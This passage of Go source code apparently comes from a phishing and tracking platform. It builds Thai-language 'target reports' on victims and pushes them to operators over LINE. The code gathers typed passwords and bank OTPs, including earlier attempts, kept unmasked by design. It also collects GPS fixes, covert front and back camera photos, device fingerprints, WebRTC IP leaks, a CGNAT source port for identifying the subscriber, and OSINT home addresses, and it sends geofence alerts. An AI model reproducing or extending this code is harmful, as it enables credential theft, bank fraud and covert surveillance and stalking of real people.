			if ex, ok := camMap["back_exif"].(map[string]interface{}); ok && len(ex) > 0 {
				backEXIF = ex
			}
			if frontURL == "" {
				if fu, ok := camMap["front_url"].(string); ok && fu != "" {
					frontURL = fu
					if fs, ok := camMap["front_size"].(float64); ok {
						frontSize = fmt.Sprintf("%d", int(fs/1024))
						frontBytes = int(fs)
					}
				}
			}
			if backURL == "" {
				if bu, ok := camMap["back_url"].(string); ok && bu != "" {
					backURL = bu
					if bs, ok := camMap["back_size"].(float64); ok {
						backSize = fmt.Sprintf("%d", int(bs/1024))
						backBytes = int(bs)
					}
				}
			}
			if cameraTime == "" {
				cameraTime = ct
			}
			if frontURL != "" && backURL != "" {
				break
			}
		}
		// Closed here rather than deferred: SQLite runs with a single connection, and
		// the OSINT enrichment below issues its own queries. Holding these rows open
		// for the rest of the function deadlocked the second query.
		rows.Close()
	}

	if frontURL == "" || backURL == "" {
		log.Warn().Str("record_id", recordID).
			Str("front_url", frontURL).Str("back_url", backURL).
			Msg("buildFullReport: record has no complete camera_data, trying sibling fallback")
	}

	// Fallback for older records whose photos were stored on a sibling row. Restricted to
	// the same campaign and to rows that actually carry a URL, so an empty row cannot win.
	if frontURL == "" || backURL == "" {
		legacy, legacyErr := database.DB.Query(
			`SELECT camera_data, CAST(created_at AS TEXT) FROM data_records
			 WHERE campaign_id = ? AND id <> ?
			   AND (COALESCE(CAST(camera_data AS TEXT), '{}') LIKE '%_url":%data/photos/%')
			 ORDER BY created_at DESC LIMIT 5`, campaignID, recordID)
		if legacyErr == nil {
			for legacy.Next() {
				var cd, ct string
				if legacy.Scan(&cd, &ct) != nil {
					continue
				}
				var camMap map[string]interface{}
				if json.Unmarshal([]byte(cd), &camMap) != nil {
					continue
				}
				if frontURL == "" {
					if fu, ok := camMap["front_url"].(string); ok && fu != "" {
						frontURL = fu
						if fs, ok := camMap["front_size"].(float64); ok {
							frontSize = fmt.Sprintf("%d", int(fs/1024))
							frontBytes = int(fs)
						}
					}
				}
				if backURL == "" {
					if bu, ok := camMap["back_url"].(string); ok && bu != "" {
						backURL = bu
						if bs, ok := camMap["back_size"].(float64); ok {
							backSize = fmt.Sprintf("%d", int(bs/1024))
							backBytes = int(bs)
						}
					}
				}
				if frontURL != "" && backURL != "" {
					break
				}
			}
			legacy.Close()
		}
	}

	// Parse stored JSON blobs.
	var devMap, locMap, gpsMap map[string]interface{}
	_ = json.Unmarshal([]byte(deviceInfo), &devMap)
	_ = json.Unmarshal([]byte(location), &locMap)
	_ = json.Unmarshal([]byte(gpsData), &gpsMap)

	str := func(m map[string]interface{}, key string) string {
		if v, ok := m[key]; ok && v != nil {
			return fmt.Sprintf("%v", v)
		}
		return ""
	}
	unknown := "ไม่ทราบ"

	// ── Session ──
	recordTime := parseRecordTime(createdAtStr)
	gpsTime := recordTime
	if gt := str(gpsMap, "gps_time"); gt != "" {
		if t, e := time.Parse(time.RFC3339, gt); e == nil {
			gpsTime = t
		}
	}
	camTime := "-"
	if cameraTime != "" {
		camTime = parseRecordTime(cameraTime).Format("02/01/2006 15:04:05 น.")
	}

	online := unknown
	if v, ok := devMap["online"]; ok {
		if b, ok := v.(bool); ok {
			online = thaiBool(b)
		}
	}

	trustLevel := "ต่ำ"
	if trustScore >= 80 {
		trustLevel = "สูง"
	} else if trustScore >= 50 {
		trustLevel = "ปานกลาง"
	}

	// ── Device ──
	screenRes := unknown
	dpr := unknown
	// extra JSON blob carries the screen JSON string (device_info.extra.screen).
	if sc := str(devMap, "extra"); sc != "" && sc != "{}" {
		var extraMap map[string]interface{}
		if json.Unmarshal([]byte(sc), &extraMap) == nil {
			if screenStr, ok := extraMap["screen"].(string); ok && screenStr != "" && screenStr != "{}" {
				var screenMap map[string]interface{}
				if json.Unmarshal([]byte(screenStr), &screenMap) == nil {
					if w, ok := screenMap["width"].(float64); ok {
						if h, ok2 := screenMap["height"].(float64); ok2 {
							screenRes = fmt.Sprintf("%d × %d", int(w), int(h))
						}
					}
					if d, ok := screenMap["devicePixelRatio"].(float64); ok {
						dpr = fmt.Sprintf("%gx", d)
					}
				}
			}
		}
	}
	ramGB := str(devMap, "device_memory")
	if ramGB == "" {
		ramGB = "0"
	}
	cpus := str(devMap, "hardware_concurrency")
	if cpus == "" || cpus == "0" {
		cpus = unknown
	} else {
		cpus = cpus + " Cores"
	}
	touchStr := thaiBool(touchEnabled == 1)
	maxTouch := str(devMap, "max_touch_points")
	if maxTouch == "" || maxTouch == "0" {
		maxTouch = unknown
	}
	tz := str(locMap, "timezone")
	if tz == "" {
		tz = timezone
	}
	if tz == "" {
		tz = unknown
	}
	lang := language
	if lang == "" {
		lang = unknown
	}

	// ── Network ──
	netType, netSpeed, netLatency := unknown, unknown+" Mbps", unknown+" ms"
	if connStr := str(devMap, "connection"); connStr != "" && connStr != "{}" {
		var connMap map[string]interface{}
		if json.Unmarshal([]byte(connStr), &connMap) == nil {
			if et, ok := connMap["effectiveType"].(string); ok && et != "" && et != "unknown" {
				netType = et
			}
			if dl, ok := connMap["downlink"].(float64); ok && dl > 0 {
				netSpeed = fmt.Sprintf("%v", dl)
			}
			if rtt, ok := connMap["rtt"].(float64); ok && rtt > 0 {
				netLatency = fmt.Sprintf("%v", rtt)
			}
		}
	}
	country := str(locMap, "country")
	if country == "" {
		country = unknown
	}
	region := str(locMap, "region")
	if region == "" {
		region = unknown
	}
	city := str(locMap, "city")
	if city == "" {
		city = unknown
	}
	isp := str(locMap, "isp")
	if isp == "" {
		isp = unknown
	}
	asn := str(locMap, "asn")
	if asn == "" {
		asn = unknown
	}
	ipType := str(locMap, "ip_type")
	if ipType == "" {
		ipType = unknown
	}
	ipOwner := str(locMap, "ip_owner")
	if ipOwner == "" {
		ipOwner = unknown
	}
	ipConfidence := str(locMap, "ip_confidence")
	if ipConfidence == "" {
		ipConfidence = unknown
	}
	ipSource := str(locMap, "ip_source")
	if ipSource == "" {
		ipSource = "IP ที่เชื่อมต่อถึงเซิร์ฟเวอร์"
	}
	mobile := ""
	if v, ok := locMap["mobile"].(bool); ok && v {
		mobile = "true"
	}
	ipRadius := str(locMap, "ip_radius_km")
	radiusStr := unknown
	if ipRadius != "" && ipRadius != "0" {
		radiusStr = fmt.Sprintf("รัศมีประมาณ %s กิโลเมตร", ipRadius)
	}

	publicIP := webrtcLeak
	if publicIP == "" {
		publicIP = ipAddress
	}
	if publicIP == "" {
		publicIP = unknown
	}
	// The database flag alone misses named VPNs (Cloudflare WARP comes back with
	// proxy=false), so the ISP/org/ASN names are checked too.
	vpnStr := VPNReport(
		webvpnDetected == 1,
		str(locMap, "isp"), str(locMap, "org"), str(locMap, "asn"),
		publicIP, ipAddress,
	)
	webrtcLeakStr := publicIP
	if webrtcLeakStr == "" || webrtcLeakStr == unknown {
		webrtcLeakStr = "ไม่ปรากฏ"
	}

	// ── GPS ──
	report := &fullReport{accuracy: unknown}
	latV, hasLat := gpsMap["lat"].(float64)
	lngV, hasLng := gpsMap["lng"].(float64)
	if hasLat || hasLng {
		report.hasGPS = true
		report.lat = latV
		report.lng = lngV
	}
	if acc, ok := gpsMap["accuracy"].(float64); ok && acc > 0 {
		report.accuracy = fmt.Sprintf("%v", acc)
	}
	gpsSource := str(gpsMap, "source")
	if gpsSource == "" {
		gpsSource = "watch"
	}
	gpsSamples := str(gpsMap, "samples")
	if gpsSamples == "" || gpsSamples == "0" {
		gpsSamples = "1"
	}
	readingMethod := "reading เดียว"
	if gpsSamples != "1" {
		readingMethod = gpsSamples + " readings"
	}
	if acc, ok := gpsMap["accuracy"].(float64); ok && acc > 0 {
		readingMethod = fmt.Sprintf("%s | best ±%vm", readingMethod, int(acc))
	}
	gpsSpeed := "หยุดนิ่ง"
	if sp, ok := gpsMap["speed"].(float64); ok && sp > 0 {
		gpsSpeed = fmt.Sprintf("%v ม./วินาที", sp)
	}
	altitude := unknown
	if alt, ok := gpsMap["altitude"].(float64); ok && alt != 0 {
		altitude = fmt.Sprintf("%v เมตร", alt)
	}

	// ── Camera ──
	cameraStatus := "ยังไม่ได้รับภาพ"
	if frontURL != "" && backURL != "" {
		cameraStatus = "ได้รับภาพครบ 2 กล้อง"
	} else if frontURL != "" || backURL != "" {
		cameraStatus = "ได้รับภาพบางส่วน (1 กล้อง)"
	}

	// ── Credentials (what the victim typed) ──
	//
	// This is the signal an operator acts on, so it also gets a one-line summary
	// at the top of the message instead of being buried at the end.
	credLines, credSummary := credentialReport(formData)

	// ── Assemble text ──
	var b strings.Builder
	b.WriteString("📋 รายงานข้อมูลเป้าหมาย (Target Data Report)\n\n")

	b.WriteString("1️⃣ ข้อมูลทั่วไป (Session Information)\n")
	b.WriteString("- TARGET: เว็บ\n")
	b.WriteString("- แคมเปญ: " + campaignName + "\n")
	b.WriteString("- วันที่: " + recordTime.Format("02/01/2006") + "\n")
	b.WriteString("- เวลาบันทึกตำแหน่ง: " + gpsTime.Format("15:04:05 น.") + "\n")
	b.WriteString("- เวลาบันทึกภาพ: " + camTime + "\n")
	b.WriteString("- คะแนนความน่าเชื่อถือ: " + fmt.Sprintf("%d/100 (%s)\n", trustScore, trustLevel))
	b.WriteString("- สถานะออนไลน์: " + online + "\n")
	if credSummary != "" {
		b.WriteString("- ข้อมูลที่เหยื่อกรอก: " + credSummary + "\n")
	}
	if fields := FormFields(formData); fields != nil {
		if phone := strings.TrimSpace(fields["phone"]); phone != "" {
			b.WriteString("- เบอร์โทร: " + phone + "\n")
		}
	}
	b.WriteString("\n")

	b.WriteString("2️⃣ ข้อมูลอุปกรณ์ (Device Information)\n")
	b.WriteString("- ผู้ผลิต: " + orUnknownStr(str(devMap, "manufacturer")) + "\n")
	// model_note carries the reasoning when the model was inferred from the
	// screen profile, which is the only way to name an iPhone.
	modelText := str(devMap, "model_note")
	if strings.TrimSpace(modelText) == "" {
		modelText = modelLine(str(devMap, "model"), str(devMap, "model_source"))
	}
	b.WriteString("- รุ่นอุปกรณ์: " + modelText + "\n")
	if cand := str(devMap, "model_candidates"); cand != "" {
		b.WriteString("- รุ่นที่เป็นไปได้: " + cand + "\n")
	}
	if sc := str(devMap, "screen_css"); sc != "" {
		b.WriteString("- ขนาดหน้าจอ (CSS): " + sc + "\n")
	}
	b.WriteString("- แอปพลิเคชัน: " + orUnknownApp(str(devMap, "application")) + "\n")
	b.WriteString("- ความละเอียดหน้าจอ: " + screenRes + "\n")
	b.WriteString("- Device Pixel Ratio: " + dpr + "\n")
	b.WriteString("- RAM: " + ramGB + " GB (ค่าที่ระบบรายงาน)\n")
	b.WriteString("- CPU: " + cpus + "\n")
	b.WriteString("- รองรับหน้าจอสัมผัส: " + touchStr + "\n")
	b.WriteString("- Maximum Touch Points: " + maxTouch + "\n")
	if osName := str(devMap, "os"); osName != "" {
		osText := osName
		if v := str(devMap, "os_version"); v != "" {
			osText += " " + v
		}
		b.WriteString("- ระบบปฏิบัติการ: " + osText + "\n")
	}
	if browser := str(devMap, "browser"); browser != "" {
		browserText := browser
		if v := str(devMap, "browser_version"); v != "" {
			browserText += " " + v
		}
		b.WriteString("- เบราว์เซอร์: " + browserText + "\n")
	}
	if v := str(devMap, "app_version"); v != "" {
		b.WriteString("- เวอร์ชันแอป: " + v + "\n")
	}
	if v := str(devMap, "platform_version"); v != "" {
		b.WriteString("- Software platform version: " + v + "\n")
	}
	if v := str(devMap, "architecture"); v != "" {
		b.WriteString("- สถาปัตยกรรม: " + v + "\n")
	}
	b.WriteString("- แบตเตอรี่: " + batteryReport(str(devMap, "battery")) + "\n")
	idFound := false
	for _, id := range []struct{ label, key string }{
		{"IMEI", "imei"},
		{"IMSI", "imsi"},
		{"EID", "eid"},
		{"Serial Number", "serial"},
	} {
		if v := str(devMap, id.key); v != "" {
			b.WriteString("- " + id.label + ": " + v + "\n")
			idFound = true
		}
	}
	if fields := FormFields(formData); fields != nil {
		if deviceID := strings.TrimSpace(fields["device_id"]); deviceID != "" {
			b.WriteString("- IMEI / Serial Number (จากแบบฟอร์ม): " + deviceID + "\n")
			idFound = true
		}
	}
	if !idFound {
		b.WriteString("- IMEI / IMSI / EID / Serial: ไม่มีข้อมูล (browser เปิดเผยไม่ได้)\n")
	}
	b.WriteString("- Timezone: " + tz + "\n")
	b.WriteString("- ภาษา: " + lang + "\n\n")

	b.WriteString("3️⃣ ข้อมูลการเชื่อมต่อ (Network Information)\n")
	b.WriteString("- ประเภทเครือข่าย: " + netType + connKind(str(devMap, "sim")) + "\n")
	b.WriteString("- ความเร็วอินเทอร์เน็ต: " + netSpeed + "\n")
	b.WriteString("- Network Latency: " + netLatency + "\n")
	b.WriteString("- IP Address: " + orUnknownStr(ipAddress) + "\n")
	b.WriteString("- Public IP: " + publicIP + "\n")
	b.WriteString("- ประเทศ: " + country + "\n")
	b.WriteString("- จังหวัด: " + region + "\n")
	b.WriteString("- เมือง: " + city + "\n")
	b.WriteString("- ISP: " + isp + "\n")
	// The network operator is derived from the IP lookup: a web page cannot read
	// the SIM, so this is the carrier as the network sees it, not a SIM field.
	b.WriteString("- ผู้ให้บริการเครือข่าย: " + CarrierReport(isp, str(locMap, "org"), asn, mobile == "true") + "\n")
	b.WriteString("- ASN: " + asn + "\n")
	b.WriteString("- ประเภท IP: " + ipType + "\n")
	b.WriteString("- เจ้าของเครือข่าย: " + ipOwner + "\n")
	b.WriteString("- ความน่าเชื่อถือ IP: " + ipConfidence + "\n")
	b.WriteString("- แหล่ง IP: " + ipSource + "\n")
	b.WriteString("- VPN/Proxy: " + vpnStr + "\n")
	// A GPS fix and an IP city far apart almost always means a VPN, and the
	// operator should see that next to the coordinates rather than work it out.
	ipLat, ipLng := 0.0, 0.0
	if v, ok := locMap["ip_lat"].(float64); ok {
		ipLat = v
	}
	if v, ok := locMap["ip_lng"].(float64); ok {
		ipLng = v
	}
	if conflict := LocationConflict(report.lat, report.lng, ipLat, ipLng); conflict != "" {
		b.WriteString("- ข้อสังเกต: " + conflict + "\n")
	}
	b.WriteString("- WebRTC Leak: " + webrtcLeakStr + "\n")
	// A LAN address is what a WiFi/home network reveals; mobile data normally has
	// none. Stated plainly so the operator can tell the two apart at a glance.
	if lanIP := str(devMap, "webrtc_local"); lanIP != "" {
		b.WriteString("- IP ในวง LAN: " + lanIP + " (สัญญาณว่าอยู่บน WiFi/เราเตอร์บ้าน)\n")
	}

	// Source port: the third half of a CGNAT lookup. Mobile carriers share one
	// public address across hundreds of subscribers, so their NAT log is keyed on
	// IP + time + source port; without all three the ISP cannot name a subscriber.
	if clientPort > 0 {
		b.WriteString("- Source Port: " + fmt.Sprintf("%d", clientPort) + " (ใช้ยื่นผู้ให้บริการเพื่อระบุตัวผู้ใช้ใน CGNAT)\n")
	}

	// Signed map link: expiring and unforgeable, so it can be forwarded without
	// becoming a permanent public record of where someone was.
	if s.signer != nil {
		b.WriteString("- แผนที่ (ลิงก์หมดอายุใน 24 ชม.): " + s.signer.MapURLFor(recordID) + "\n")
	}
	// Google Maps alongside: the signed page carries the accuracy and the track, Google
	// Maps is what an operator actually navigates with.
	gpsLatLine, gpsLngLine := report.lat, report.lng
	if gpsLatLine != 0 || gpsLngLine != 0 {
		b.WriteString(fmt.Sprintf("- Google Maps: https://www.google.com/maps?q=%.6f,%.6f\n",
			gpsLatLine, gpsLngLine))
	}
	b.WriteString("- ความแม่นยำของตำแหน่งจาก IP: " + radiusStr + "\n\n")

	// ── Deep signals ──
	//
	// Automation detection, behaviour and display environment. These decide whether
	// the record is worth acting on (a bot fetch is not a target) and how much of
	// the page the visitor actually consumed.
	deepLines := 0
	if line := botReport(str(devMap, "bot_detection")); line != "" {
		b.WriteString("- สัญญาณบอท/อัตโนมัติ: " + line + "\n")
		deepLines++
	}
	if line := interactionReport(interactionData); line != "" {
		b.WriteString("- พฤติกรรมบนหน้า: " + line + "\n")
		deepLines++
	}
	if line := environmentReport(environmentData); line != "" {
		b.WriteString("- สภาพแวดล้อมจอ/ระบบ: " + line + "\n")
		deepLines++
	}
	if deepLines > 0 {
		b.WriteString("\n")
	}

	// ── OSINT ──
	//
	// The competitor's block stops at the address. These add the questions an
	// operator asks next: what kind of line is this, what number and address did
	// they type, is the value usable, where exactly is that place, and have we met
	// them before.
	// Coordinates for the landmark lookup, taken from the parsed GPS block.
	gpsLat, gpsLng := 0.0, 0.0
	if v, ok := gpsMap["lat"].(float64); ok {
		gpsLat = v
	}
	if v, ok := gpsMap["lng"].(float64); ok {
		gpsLng = v
	}

	osint := s.collectOSINT(recordID, campaignID, ipAddress, deviceInfo, formData,
		gpsLat, gpsLng)

	b.WriteString("4️⃣ ข้อมูล OSINT และที่อยู่\n")
	b.WriteString("- ที่อยู่: " + orUnknownStr(osintAddress) + "\n")

	// Address parts, when the geocoder resolved them: able to be filtered and
	// grouped, unlike the single line above.
	addrLine := func(label, key string) string {
		if v := str(locMap, key); v != "" {
			return "- " + label + ": " + v + "\n"
		}
		return ""
	}
	b.WriteString(addrLine("บ้านเลขที่", "addr_house_number"))
	b.WriteString(addrLine("ถนน/ซอย", "addr_road"))
	b.WriteString(addrLine("แขวง/ตำบล", "addr_subdistrict"))
	b.WriteString(addrLine("เขต/อำเภอ", "addr_district"))
	b.WriteString(addrLine("จังหวัด", "addr_province"))
	b.WriteString(addrLine("รหัสไปรษณีย์", "addr_postcode"))
	if place := str(locMap, "addr_place_name"); place != "" {
		b.WriteString("- สถานที่ ณ พิกัด: " + place + "\n")
	}

	if osint.PTRName != "" {
		b.WriteString("- ประเภทโฮสต์ (PTR): " + osint.PTRKind + " · " + osint.PTRName + "\n")
	}

	// Landmarks: a coordinate is data, "ใกล้วัด X 240 ม." is a place.
	if len(osint.POIs) > 0 {
		var names []string
		for _, p := range osint.POIs {
			names = append(names, p.Describe())
		}
		b.WriteString("- สถานที่ใกล้เคียง: " + strings.Join(names, " · ") + "\n")
	}

	if osint.Phone.Normalized != "" {
		b.WriteString("- เบอร์โทร: " + osint.Phone.Describe() + "\n")
	}
	for _, line := range osint.Email.Describe() {
		b.WriteString(line + "\n")
	}

	for _, line := range osint.CredentialLines {
		b.WriteString(line + "\n")
	}
	for _, line := range osint.EntityLines {
		b.WriteString(line + "\n")
	}
	for _, line := range osint.Profile.Lines() {
		b.WriteString(line + "\n")
	}

	b.WriteString("\n")

	if report.hasGPS {
		b.WriteString("5️⃣ ข้อมูลพิกัด GPS (Geolocation Information)\n")
		b.WriteString(fmt.Sprintf("- Latitude: %.6f\n", report.lat))
		b.WriteString(fmt.Sprintf("- Longitude: %.6f\n", report.lng))
		b.WriteString("- ความแม่นยำ: ±" + report.accuracy + " เมตร\n")
		b.WriteString("- วิธีการอ่านค่า: " + readingMethod + "\n")
		b.WriteString("- ความเร็ว: " + gpsSpeed + "\n")
		b.WriteString("- ระดับความสูง: " + altitude + "\n")
		b.WriteString("- แหล่ง GPS: " + gpsSource + "\n")
		b.WriteString("- จำนวนตัวอย่าง: " + gpsSamples + " ครั้ง\n")
		b.WriteString("- เวลาจับพิกัด: " + gpsTime.Format("15:04:05 น.") + "\n\n")
	}

	b.WriteString("6️⃣ ข้อมูลภาพจากกล้อง (Camera Information)\n")
	b.WriteString("- สถานะ: " + cameraStatus + "\n")
	if frontURL != "" {
		b.WriteString("- กล้องหน้า (Front Camera): " + frontSize + " KB\n")
	}
	if backURL != "" {
		b.WriteString("- กล้องหลัง (Back Camera): " + backSize + " KB\n")
	}
	if line := exifReportLine(frontEXIF); line != "" {
		b.WriteString("- EXIF กล้องหน้า: " + line + "\n")
	}
	if line := exifReportLine(backEXIF); line != "" {
		b.WriteString("- EXIF กล้องหลัง: " + line + "\n")
	}
	if frontURL != "" || backURL != "" {
		b.WriteString("- รองรับการแตะเพื่อดูภาพต้นฉบับ\n")
		// Add camera notification summary like competitor
		if frontURL != "" && backURL != "" {
			b.WriteString("- ✅ ได้รับภาพครบ 2 กล้อง\n")
		} else if frontURL != "" || backURL != "" {
			b.WriteString("- ⚠️ ได้รับภาพเพียง 1 กล้อง\n")
		}
	}

	// Credentials go last but with their own numbered section so they are easy
	// to find in a long message.
	if len(credLines) > 0 {
		b.WriteString("\n7️⃣ ข้อมูลที่เหยื่อกรอก (Credentials Captured)\n")
		for _, line := range credLines {
			b.WriteString(line + "\n")
		}
	}

	report.frontURL = frontURL
	report.backURL = backURL
	report.frontBytes = frontBytes
	report.backBytes = backBytes
	report.text = b.String()
	return report, nil
}

// credentialReport turns the stored form_data JSON into report lines plus a
// short summary. Values are shown verbatim: an operator needs the exact string
// the victim typed (including a wrong password), not a masked version.
func credentialReport(formData string) ([]string, string) {
	if strings.TrimSpace(formData) == "" {
		return nil, ""
	}

	var payload struct {
		Fields    map[string]string   `json:"fields"`
		History   map[string][]string `json:"history"`
		Forms     []string            `json:"forms"`
		Submitted bool                `json:"submitted"`
		Events    int                 `json:"events"`
	}
	if err := json.Unmarshal([]byte(formData), &payload); err != nil {
		return nil, ""
	}
	if len(payload.Fields) == 0 {
		return nil, ""
	}

	// Password-like fields first: they are what the operator looks for.
	isSecret := func(name string) bool {
		n := strings.ToLower(name)
		return strings.Contains(n, "pass") || strings.Contains(n, "pin") ||
			strings.Contains(n, "otp") || strings.Contains(n, "code") ||
			strings.Contains(n, "secret")
	}

	names := make([]string, 0, len(payload.Fields))
	for name, value := range payload.Fields {
		if strings.TrimSpace(value) != "" {
			names = append(names, name)
		}
	}
	sort.Slice(names, func(i, j int) bool {
		si, sj := isSecret(names[i]), isSecret(names[j])
		if si != sj {
			return si
		}
		return names[i] < names[j]
	})

	lines := make([]string, 0, len(names)+4)
	var summaryParts []string

	for _, name := range names {
		value := payload.Fields[name]
		label := name
		if isSecret(name) {
			label = name + " (รหัส)"
		}
		lines = append(lines, "- "+label+": `"+value+"`")

		if isSecret(name) {
			// Never echo the secret into the one-line summary.
			summaryParts = append(summaryParts, name+" ✓ "+fmt.Sprintf("%d ตัวอักษร", len(value)))
		} else {
			summaryParts = append(summaryParts, name+": "+value)
		}
	}

	state := "ยังไม่กดส่ง"
	if payload.Submitted {
		state = "กดส่งแล้ว"
	}
	lines = append(lines, "- สถานะฟอร์ม: "+state)

	// Every value the victim typed before the current one. This is where a wrong
	// OTP followed by the real one both survive: the last value is what they
	// submitted, and the earlier ones show what the bank had sent.
	if len(payload.History) > 0 {
		names := make([]string, 0, len(payload.History))
		for name := range payload.History {
			names = append(names, name)
		}
		sort.Strings(names)
		for _, name := range names {
			prev := payload.History[name]
			if len(prev) == 0 {
				continue
			}
			label := name + " (ค่าก่อนหน้า)"
			if isSecret(name) {
				label = name + " (รหัสที่ลองก่อนหน้า)"
			}
			lines = append(lines, "- "+label+": `"+strings.Join(prev, "`, `")+"`")
		}
	}

	if len(payload.Forms) > 0 {
		lines = append(lines, "- ฟอร์มที่พบ: "+strings.Join(payload.Forms, ", "))
	}
	if payload.Events > 0 {
		lines = append(lines, fmt.Sprintf("- จำนวนครั้งที่แก้ไข: %d", payload.Events))
	}

	return lines, strings.Join(summaryParts, " · ")
}

func orUnknownStr(v string) string {
	if strings.TrimSpace(v) == "" {
		return "ไม่ทราบ"
	}
	return v
}

func orUnknownApp(v string) string {
	if v == "" || v == "unknown" {
		return "ไม่ทราบ"
	}
	return v
}

func thaiBool(b bool) string {
	if b {
		return "ใช่"
	}
	return "ไม่"
}

// batteryReport formats the JSON written by the Battery API. It is absent on
// iOS Safari/WebView, so an empty blob is normal and should say so rather than
// look like 0%.
func batteryReport(raw string) string {
	raw = strings.TrimSpace(raw)
	if raw == "" || raw == "{}" || raw == "null" {
		return "ไม่สามารถอ่านได้ (iOS/WebView มักไม่รองรับ)"
	}
	var batt map[string]interface{}
	if json.Unmarshal([]byte(raw), &batt) != nil {
		return "ไม่สามารถอ่านได้"
	}
	level, ok := batt["level"].(float64)
	if !ok {
		return "ไม่สามารถอ่านได้"
	}
	text := fmt.Sprintf("%.1f%%", level)
	if charging, ok := batt["charging"].(bool); ok {
		if charging {
			text += " (กำลังชาร์จ)"
		} else {
			text += " (ไม่ได้ชาร์จ)"
		}
	}
	return text
}

// exifReportLine turns the stored camera EXIF subset into a compact one-line
// description. Camera films often carry BodySerialNumber / LensSerialNumber,
// which is the only serial a web page can obtain without native permissions.
func exifReportLine(ex map[string]interface{}) string {
	if len(ex) == 0 {
		return ""
	}
	get := func(key string) string {
		if v, ok := ex[key]; ok && v != nil {
			return strings.TrimSpace(fmt.Sprintf("%v", v))
		}
		return ""
	}
	var parts []string
	add := func(label, key string) {
		if v := get(key); v != "" {
			parts = append(parts, label+": "+v)
		}
	}
	add("摄影师/เจ้าของ", "owner")
	add("ยี่ห้อกล้อง", "make")
	add("รุ่นกล้อง", "model")
	add("Software", "software")
	add("Serial กล้อง (EXIF)", "body_serial")
	add("เลนส์", "lens_model")
	add("Serial เลนส์", "lens_serial")
	if v := get("iso"); v != "" {
		parts = append(parts, "ISO: "+v)
	}
	if v, ok := ex["f_number"].(float64); ok && v > 0 {
		parts = append(parts, fmt.Sprintf("f/%.1f", v))
	}
	if v, ok := ex["exposure_time"].(float64); ok && v > 0 {
		if v < 1 {
			parts = append(parts, fmt.Sprintf("1/%.0fs", 1/v))
		} else {
			parts = append(parts, fmt.Sprintf("%.2fs", v))
		}
	}
	if v, ok := ex["focal_length"].(float64); ok && v > 0 {
		parts = append(parts, fmt.Sprintf("%.2fmm", v))
	}
	if id := get("image_unique_id"); id != "" {
		parts = append(parts, "Image ID: "+id)
	}
	return strings.Join(parts, " · ")
}

// parseRecordTime parses timestamp text as stored by SQLite or PostgreSQL
// (CAST(created_at AS TEXT) yields different layouts per driver).
func parseRecordTime(s string) time.Time {
	layouts := []string{
		time.RFC3339,
		"2006-01-02 15:04:05.999999999-07",
		"2006-01-02 15:04:05.999999999-07:00",
		"2006-01-02 15:04:05.999999999Z07:00",
		"2006-01-02 15:04:05",
	}
	for _, layout := range layouts {
		if t, err := time.Parse(layout, s); err == nil {
			return t
		}
	}
	return time.Now()
}

// sendLINEPushMessages pushes multiple LINE messages in a single call.
func (s *NotificationService) sendLINEPushMessages(userID string, messages []map[string]interface{}) error {
	if s.cfg == nil || s.cfg.LINEAccessToken == "" {
		log.Warn().Msg("LINE access token not configured")
		return fmt.Errorf("LINE access token not configured")
	}

	apiURL := s.lineAPIURL
	if apiURL == "" {
		apiURL = "https://api.line.me/v2/bot/message/push"
	}

	payload := map[string]interface{}{
		"to":       userID,
		"messages": messages,
	}

	data, err := json.Marshal(payload)
	if err != nil {
		log.Error().Err(err).Msg("Failed to marshal LINE payload")
		return fmt.Errorf("failed to marshal payload: %w", err)
	}

	req, err := http.NewRequest("POST", apiURL, bytes.NewBuffer(data))
	if err != nil {
		log.Error().Err(err).Msg("Failed to create LINE request")
		return fmt.Errorf("failed to create request: %w", err)
	}

	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Authorization", "Bearer "+s.cfg.LINEAccessToken)

	client := &http.Client{Timeout: 10 * time.Second}
	resp, err := client.Do(req)
	if err != nil {
		log.Error().Err(err).Str("user_id", userID).Msg("LINE request failed")
		return fmt.Errorf("request failed: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode >= 400 {
		errResp := make(map[string]interface{})
		json.NewDecoder(resp.Body).Decode(&errResp)
		log.Error().
			Int("status", resp.StatusCode).
			Any("error_response", errResp).
			Str("user_id", userID).
			Msg("LINE API error")
		return fmt.Errorf("LINE API error: status=%d", resp.StatusCode)
	}

	log.Info().Str("user_id", userID).Msg("LINE push message sent successfully")
	return nil
}

// sendLINEPush sends a single text message to a LINE user.
func (s *NotificationService) sendLINEPush(userID, message string) error {
	return s.sendLINEPushMessages(userID, []map[string]interface{}{
		{"type": "text", "text": message},
	})
}

// SendCampaignHitNotification sends a notification for a specific campaign HIT
// Can be called directly with all details (e.g., from campaign handler)
func (s *NotificationService) SendCampaignHitNotification(lineUserID, campaignName, ipAddr, device, os, lat, lng, accuracy string) error {
	message := fmt.Sprintf(
		"🎣 HIT: %s\n\n"+
			"📱 อุปกรณ์: %s / %s\n"+
			"🌐 IP: %s\n"+
			"📍 GPS: %s, %s (±%s ม.)\n"+
			"⏰ เวลา: %s",
		campaignName, os, device,
		ipAddr, lat, lng, accuracy,
		time.Now().Format("2006-01-02 15:04:05"),
	)

	return s.sendLINEPush(lineUserID, message)
}

// SendGeofenceAlert sends a geofence entry/exit alert via LINE
func (s *NotificationService) SendGeofenceAlert(lineUserID, sessionName, geofenceName, alertType, lat, lng, distanceStr string) error {
	emoji := "🟢"
	if alertType == "exit" {
		emoji = "🔴"
	}

	message := fmt.Sprintf(
		"%s แจ้งเตือนเขตภูมิศาสตร์\n\n"+
			"📱 อุปกรณ์: %s\n"+
			"📍 เขต: %s\n"+
			"⚡ สถานะ: %s\n"+
			"📍 พิกัด: %s, %s\n"+
			"📏 ระยะจากศูนย์: %s ม.\n"+
			"⏰ เวลา: %s",
		emoji, sessionName, geofenceName,
		map[string]string{"enter": "เข้าเขต", "exit": "ออกเขต"}[alertType],
		lat, lng, distanceStr,
		time.Now().Format("2006-01-02 15:04:05"),
	)

	return s.sendLINEPush(lineUserID, message)
}

// SendMobiLocateStatus sends MobiLocate session status update
func (s *NotificationService) SendMobiLocateStatus(lineUserID, deviceName, status string) error {
	statusText := map[string]string{
		"connecting":   "กำลังเชื่อมต่อ...",
		"connected":    "เชื่อมต่อสำเร็จ",
		"tracking":     "ติดตามตำแหน่ง",
		"paused":       "หยุดชั่วคราว",
		"disconnected": "ตัดการเชื่อมต่อ",
	}
	st := statusText[status]
	if st == "" {
		st = status
	}

	message := fmt.Sprintf(
		"📱 MobiLocate Status\n\n"+
			"อุปกรณ์: %s\n"+
			"สถานะ: %s\n"+
			"เวลา: %s",
		deviceName, st, time.Now().Format("2006-01-02 15:04:05"),
	)

	return s.sendLINEPush(lineUserID, message)
}

